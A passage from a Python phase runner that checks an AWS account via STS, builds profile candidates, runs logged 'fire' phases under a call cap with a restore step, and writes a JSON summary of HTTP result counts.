    acct = sts.get("account")
    if sts.get("error") or (acct and acct != ACCT_EXPECT):
        json.dump({"fatal": "STS_FAIL_OR_ACCOUNT_MISMATCH", "sts": sts, "expect": ACCT_EXPECT},
                  open(os.path.join(OUT, "fire_fatal.json"), "w"), ensure_ascii=False, indent=1)
        log("FIRE_FATAL sts=%s" % json.dumps(sts, ensure_ascii=False)[:400])
        raise SystemExit("STS_FAIL_OR_ACCOUNT_MISMATCH")
    orig = phase_s1(c)
    st = _state_load()
    st["orig"] = orig
    _state_save(st)
    prof = resolve_profiles(c)
    acct_for_arn = acct or ACCT_EXPECT
    cands = build_profile_candidates(acct_for_arn, "us-east-1", prof.get("profiles") or [])
    _STATE["profile_candidates"] = cands
    json.dump({"acct_sha12": sha12(c["ak"]), "account": acct_for_arn,
               "list": {k: prof.get(k) for k in ("http", "via", "err_code", "err_msg", "raw_http", "raw_err_code")},
               "profiles": prof.get("profiles"), "candidates": cands},
              open(os.path.join(OUT, "profile_candidates.json"), "w"), ensure_ascii=False, indent=1, default=str)
    log("S1B candidates(%d)=%s" % (len(cands), cands[:6]))
    phase_s2(c)
    phase_s3(c)
    phase_s4(c)
    restore_mode(c, "S5_RESTORE")
    log("FIRE_DONE calls=%d fires=%d" % (_STATE["calls"], _STATE["fires"]))


def phase_sum():
    os.makedirs(OUT, exist_ok=True)
    cands = _cands()
    if cands:
        _STATE["cred"] = cands[0]
    wd = safety_restore()
    counts = {}
    for b in ("sts.jsonl", "ctl.jsonl", "fires_s1.jsonl", "fires_s3.jsonl", "fires_s4.jsonl"):
        p = os.path.join(OUT, b)
        n = 0
        http = {}
        if os.path.exists(p):
            for line in open(p, encoding="utf-8"):
                line = line.strip()
                if not line:
                    continue
                n += 1
                try:
                    r = json.loads(line)
                    k = str(r.get("http") or r.get("skipped") or "?")
                    http[k] = http.get(k, 0) + 1
                except Exception:
                    pass
        counts[b] = {"n": n, "http": http}
    st = _state_load()
    sm = scan_models()
    extra = {}
    for b in ("profiles.json", "profile_candidates.json", "s1_baseline.json", "s2_summary.json",
              "s3_summary.json", "s4_readback.json", "restore.json", "restore_watchdog.json"):
        p = os.path.join(OUT, b)
        if os.path.exists(p):
            try:
                extra[b] = json.load(open(p, encoding="utf-8"))
            except Exception:
                extra[b] = "unreadable"
    summ = {"tag": TAG, "intent": INTENT, "t0": iso(t0_epoch()), "deadline": iso(deadline_epoch()),
            "cap": CAP, "calls_used": _STATE["calls"], "fires": _STATE["fires"], "counts": counts,
            "state": st, "watchdog": wd, "sdk_scan_at_sum": sm, "artifacts": extra, "generated": iso()}
    json.dump(summ, open(os.path.join(OUT, "summary.json"), "w"), ensure_ascii=False, indent=1)
    log(json.dumps({"calls_used": _STATE["calls"], "fires": _STATE["fires"], "counts": counts,
                    "state": st, "watchdog": wd}, ensure_ascii=False)[:1800])
    log("SUM_DONE")


def phase_wait():
    d = t0_epoch() - time.time()
    sleeps = max(0.0, min(d, 540.0))
    log("wait %s remaining=%.0fs sleep=%.0fs" % (iso(), d, sleeps))
    if sleeps > 0:
        time.sleep(sleeps)
    log("wait done %s remaining=%.0fs" % (iso(), t0_epoch() - time.time()))


def main():
    ph = (sys.argv[1] if len(sys.argv) > 1 else "").upper()
    handlers = {"PREFLIGHT": phase_preflight, "WAIT": phase_wait, "FIRE": phase_fire, "SUM": phase_sum}
    if ph not in handlers:
        raise SystemExit("usage: runner_fablegfix3_744319.py PREFLIGHT|WAIT|FIRE|SUM")
    try:
        handlers[ph]()
    except SystemExit:
        raise
    except Exception:
        log("EXCEPTION in %s" % ph)
        log(traceback.format_exc()[-3000:])
        raise


if __name__ == "__main__":
    main()
